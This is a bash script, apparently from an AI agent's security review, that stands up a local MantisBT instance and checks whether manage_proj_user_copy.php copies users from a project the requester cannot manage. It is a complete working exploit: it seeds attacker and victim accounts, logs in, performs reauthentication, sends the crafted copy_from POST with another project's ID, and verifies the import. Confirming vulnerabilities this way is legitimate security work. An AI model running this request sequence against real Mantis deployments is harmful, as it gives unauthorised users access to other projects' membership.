#!/bin/bash
# Agent152: prove manage_proj_user_copy.php has no SRC-project check (agent117 TOP).
# Throwaway CI-only creds via env; this script never prints passwords/tokens.
set -u
BASE="${BASE:-http://127.0.0.1:8080}"
SRC_DIR="${SRC_DIR:?SRC_DIR required}"
RESULTS="${RESULTS:-$PWD/agent152_results.txt}"
WORK="$(mktemp -d)"
JAR="$WORK/jar.txt"
: > "$RESULTS"; : > "$WORK/log.txt"
note(){ echo "$*" | tee -a "$WORK/log.txt"; }
res(){ echo "$*" >> "$RESULTS"; }
export ATTACKER_PASS='Attacker152Pass!' VICTIM_PASS='Victim152Pass!'

extract(){ # file fieldname
  sed -nE "s/.*name=\"$2\" value=\"([^\"]+)\".*/\1/p" "$1" | head -1
}
loc_of(){ # headersfile -> Location or meta-refresh url from bodyfile $2
  { grep -i '^Location:' "$1" | tail -1 | sed -E 's/^Location:[[:space:]]*//;s/\r$//' ; } || true
}
abs_url(){ case "$1" in http*) echo "$1";; /*) echo "$BASE$1";; *) echo "$BASE/$1";; esac; }

# --- start php built-in server (docroot = mantis checkout) ---
curl(){ command curl --max-time 60 "$@"; }
export -f curl 2>/dev/null || true
( cd "$SRC_DIR" && setsid nohup php -S 127.0.0.1:8080 </dev/null >"$WORK/server.log" 2>&1 & echo $! > "$WORK/server.pid" )
trap '[ -f "$WORK/server.pid" ] && kill "$(cat "$WORK/server.pid" 2>/dev/null)" 2>/dev/null; true' EXIT
for i in $(seq 1 30); do curl -s -o /dev/null "$BASE/login_page.php" && break; sleep 1; done
note "server_up_try_done"

# --- wait DB + programmatic install via curl (upstream docs: admin/install.php; cf build/ci_install_mantis.sh) ---
php agent152-mantis/dbtool.php wait || { res "AGENT152_INSTALL=no"; res "AGENT152_IMPORTED=unknown"; res "AGENT152_CONTROL_SRC_MANAGE_DENIED=unknown"; cat "$WORK/log.txt"; exit 1; }
curl -s -o "$WORK/install.html" -w "install_http=%{http_code}\n" >> "$WORK/log.txt" \
  --data-urlencode "install=2" --data-urlencode "db_type=mysqli" \
  --data-urlencode "hostname=127.0.0.1" --data-urlencode "database_name=${DB_NAME:-bugtracker}" \
  --data-urlencode "db_username=${DB_USER:-root}" --data-urlencode "db_password=${DB_PASS:-}" \
  --data-urlencode "admin_username=${DB_USER:-root}" --data-urlencode "admin_password=${DB_PASS:-}" \
  --data-urlencode "timezone=UTC" --data-urlencode "path=" \
  "$BASE/admin/install.php"
if grep -qi "installed successfully" "$WORK/install.html" || grep -qi "Installation Complete" "$WORK/install.html"; then
  res "AGENT152_INSTALL=yes"
else
  res "AGENT152_INSTALL=no"; note "install_body_markers:"; grep -oiE "BAD|error|failed|exception" "$WORK/install.html" | sort | uniq -c | head || true
fi
php agent152-mantis/dbtool.php tables >> "$WORK/log.txt" 2>&1 || true
grep -h "TABLES=" "$WORK/log.txt" >> "$RESULTS" || true

# --- seed ---
php agent152-mantis/dbtool.php seed > "$WORK/seed.txt" 2>&1 || { res "AGENT152_SEED=no"; cat "$WORK/seed.txt"; exit 1; }
cat "$WORK/seed.txt" >> "$WORK/log.txt"
SRC_ID=$(sed -n 's/SRC_ID=//p' "$WORK/seed.txt"); DST_ID=$(sed -n 's/DST_ID=//p' "$WORK/seed.txt")
ATTACKER_ID=$(sed -n 's/ATTACKER_ID=//p' "$WORK/seed.txt"); VICTIM_ID=$(sed -n 's/VICTIM_ID=//p' "$WORK/seed.txt")
res "AGENT152_SRC_ID=$SRC_ID"; res "AGENT152_DST_ID=$DST_ID"
res "AGENT152_ATTACKER_ID=$ATTACKER_ID"; res "AGENT152_VICTIM_ID=$VICTIM_ID"
note "seeded src=$SRC_ID dst=$DST_ID attacker=$ATTACKER_ID victim=$VICTIM_ID"

# pre-check: victim NOT in DST, attacker NOT in SRC
pre_dst=$(CHECK_PROJECT=$DST_ID CHECK_USER=$VICTIM_ID php agent152-mantis/dbtool.php check | sed -n 's/COUNT=//p')
pre_src=$(CHECK_PROJECT=$SRC_ID CHECK_USER=$ATTACKER_ID php agent152-mantis/dbtool.php check | sed -n 's/COUNT=//p')
res "AGENT152_PRE_VICTIM_IN_DST_COUNT=${pre_dst:-?}"
res "AGENT152_PRE_ATTACKER_IN_SRC_COUNT=${pre_src:-?}"

# --- login helper (2-step: username page -> password page -> login.php -> cookie test) ---
do_login(){
  local user="$1" pass="$2" ret="$3"
  curl -s -c "$JAR" -b "$JAR" -o "$WORK/l1.html" "$BASE/login_page.php?return=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))' "$ret")"
  local tok; tok=$(extract "$WORK/l1.html" login_token)
  curl -s -c "$JAR" -b "$JAR" -o "$WORK/l2.html" --data-urlencode "username=$user" --data-urlencode "login_token=$tok" --data-urlencode "return=$ret" "$BASE/login_password_page.php"
  tok=$(extract "$WORK/l2.html" login_token)
  [ -n "$tok" ] || { note "login_no_token2 user=$user"; return 1; }
  curl -s -c "$JAR" -b "$JAR" -D "$WORK/l3.h" -o "$WORK/l3.html" --data-urlencode "username=$user" --data-urlencode "password=$pass" --data-urlencode "login_token=$tok" --data-urlencode "return=$ret" "$BASE/login.php"
  local loc; loc=$(loc_of "$WORK/l3.h")
  [ -n "$loc" ] && curl -s -L -c "$JAR" -b "$JAR" -o "$WORK/l4.html" "$(abs_url "$loc")"
  return 0
}
do_login attacker152 "$ATTACKER_PASS" "manage_proj_edit_page.php?project_id=$DST_ID" || { res "AGENT152_LOGIN=no"; res "AGENT152_IMPORTED=no"; res "AGENT152_CONTROL_SRC_MANAGE_DENIED=unknown"; cat "$RESULTS"; exit 1; }
res "AGENT152_LOGIN=yes"

# --- DST manage page token (attacker is MANAGER on DST) ---
get_dst_token(){
  curl -s -c "$JAR" -b "$JAR" -D "$WORK/dst.h" -o "$WORK/dst.html" -w "dst_http=%{http_code}\n" "$BASE/manage_proj_edit_page.php?project_id=$DST_ID" >> "$WORK/log.txt"
  extract "$WORK/dst.html" manage_proj_user_copy_token
}
TOK=$(get_dst_token)
note "dst_token_present=$([ -n "$TOK" ] && echo yes || echo no)"
res "AGENT152_DST_MANAGE_TOKEN_PRESENT=$([ -n "$TOK" ] && echo yes || echo no)"

# --- control: attacker GET SRC manage page (must be denied; no copy form) ---
ctl_code=$(curl -s -w "%{http_code}" -c "$JAR" -b "$JAR" -o "$WORK/src.html" "$BASE/manage_proj_edit_page.php?project_id=$SRC_ID")
if grep -q 'name="manage_proj_user_copy_token"' "$WORK/src.html"; then ctl=no; else ctl=yes; fi
res "AGENT152_CONTROL_SRC_HTTP=$ctl_code"
res "AGENT152_CONTROL_SRC_MANAGE_DENIED=$ctl"
note "control_src_http=$ctl_code denied=$ctl denied_markers=$(grep -ciE 'access denied|dont have access|not found|exception' "$WORK/src.html" || true)"

# --- POST copy_from SRC (attempt; handle reauth redirect once) ---
do_copy(){
  local tok="$1"
  curl -s -c "$JAR" -b "$JAR" -D "$WORK/copy.h" -o "$WORK/copy.html" -w "copy_http=%{http_code}\n" \
    --data-urlencode "manage_proj_user_copy_token=$tok" \
    --data-urlencode "project_id=$DST_ID" --data-urlencode "other_project_id=$SRC_ID" \
    --data-urlencode "copy_from=1" "$BASE/manage_proj_user_copy.php"
}
do_copy "$TOK" >> "$WORK/log.txt"
LOC=$(loc_of "$WORK/copy.h"); note "copy_attempt1 loc_present=$([ -n "$LOC" ] && echo yes || echo no)"
case "$LOC" in
  *reauthenticate*|*login_password_page*)
    note "reauth_redirect_seen performing_reauth"
    res "AGENT152_REAUTH_SEEN=yes"
    curl -s -c "$JAR" -b "$JAR" -o "$WORK/r1.html" "$(abs_url "$LOC")"
    rtok=$(extract "$WORK/r1.html" login_token)
    curl -s -c "$JAR" -b "$JAR" -D "$WORK/r2.h" -o "$WORK/r2.html" \
      --data-urlencode "username=attacker152" --data-urlencode "password=$ATTACKER_PASS" \
      --data-urlencode "login_token=$rtok" --data-urlencode "reauthenticate=1" \
      --data-urlencode "return=manage_proj_edit_page.php?project_id=$DST_ID" "$BASE/login.php"
    rloc=$(loc_of "$WORK/r2.h"); [ -n "$rloc" ] && curl -s -L -c "$JAR" -b "$JAR" -o /dev/null "$(abs_url "$rloc")"
    TOK=$(get_dst_token); note "dst_token_after_reauth_present=$([ -n "$TOK" ] && echo yes || echo no)"
    do_copy "$TOK" >> "$WORK/log.txt"
    LOC=$(loc_of "$WORK/copy.h"); note "copy_attempt2 done"
    ;;
  *) res "AGENT152_REAUTH_SEEN=no";;
esac
note "copy_final_loc=$(echo "$LOC" | sed -E 's/(\?|&)manage_proj_user_copy_token=[^&]*/?TOKEN/g' | cut -c1-160)"
cp "$WORK/copy.html" "$WORK/copy_final.html" 2>/dev/null || true

# --- verdict booleans: DB row + DST page shows victim ---
post_dst=$(CHECK_PROJECT=$DST_ID CHECK_USER=$VICTIM_ID php agent152-mantis/dbtool.php check | sed -n 's/COUNT=//p')
res "AGENT152_POST_VICTIM_IN_DST_COUNT=${post_dst:-?}"
if [ "${post_dst:-0}" -ge 1 ] 2>/dev/null; then res "AGENT152_IMPORTED=yes"; else res "AGENT152_IMPORTED=no"; fi
curl -s -c "$JAR" -b "$JAR" -o "$WORK/dst2.html" "$BASE/manage_proj_edit_page.php?project_id=$DST_ID"
if grep -q "victim152" "$WORK/dst2.html"; then res "AGENT152_VICTIM_VISIBLE_ON_DST_PAGE=yes"; else res "AGENT152_VICTIM_VISIBLE_ON_DST_PAGE=no"; fi

[ -f "$WORK/server.pid" ] && kill "$(cat "$WORK/server.pid")" 2>/dev/null; sleep 1; exec </dev/null
awk '{print}' "$WORK/log.txt" | grep -vE "token=|password" || true
cat "$RESULTS"
# evidence copy (no secrets: results + log only)
mkdir -p agent152-evidence && cp "$RESULTS" agent152-evidence/agent152_results.txt && cp "$WORK/log.txt" agent152-evidence/harness.log 2>/dev/null || true
exit 0
